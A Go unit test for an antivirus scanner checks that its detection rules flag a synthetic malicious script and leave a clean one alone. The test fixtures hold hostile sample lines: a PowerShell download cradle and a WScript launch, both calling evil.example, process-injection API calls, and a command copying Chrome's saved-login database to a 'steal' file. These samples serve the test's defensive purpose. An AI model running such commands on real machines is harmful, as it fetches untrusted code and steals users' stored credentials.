package av

import "testing"

func TestV5ScriptDetectorsAndCleanFP(t *testing.T) {
	ps := `powershell -enc SQBFAFgA (iwr http://evil.example/a.ps1 -UseBasicParsing); [System.Runtime.InteropServices.Marshal]::Copy; VirtualAlloc; CreateRemoteThread; FromBase64String('AAAA')`
	vbs := `Set sh = CreateObject("WScript.Shell"): sh.Run "powershell -enc AAAA http://evil.example/x"`
	browser := `Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Login Data" C:\temp\steal.db; sqlite3`
	script := []byte(ps + "\n" + vbs + "\n" + browser)
	r := avScanBytes(t, "stage.ps1", script, nil)
	for _, rule := range []string{"POWERSHELL_DOWNLOAD_CRADLE", "SCRIPT_INJECTION_APIS", "WSCRIPT_SHELL_EXEC", "CREDENTIAL_ACCESS_BROWSER"} {
		if !hasFinding(r, rule, "stage.ps1", "") {
			t.Fatalf("missing %s: %+v", rule, r.Findings)
		}
	}
	clean := []byte("Write-Host 'hello world'\nGet-ChildItem | Format-Table\n# document about amsi and lsass\n")
	rc := avScanBytes(t, "clean.ps1", clean, nil)
	if len(rc.Findings) != 0 || rc.State != "clear" || rc.Score != 0 {
		t.Fatalf("clean script FP: %+v", rc)
	}
}
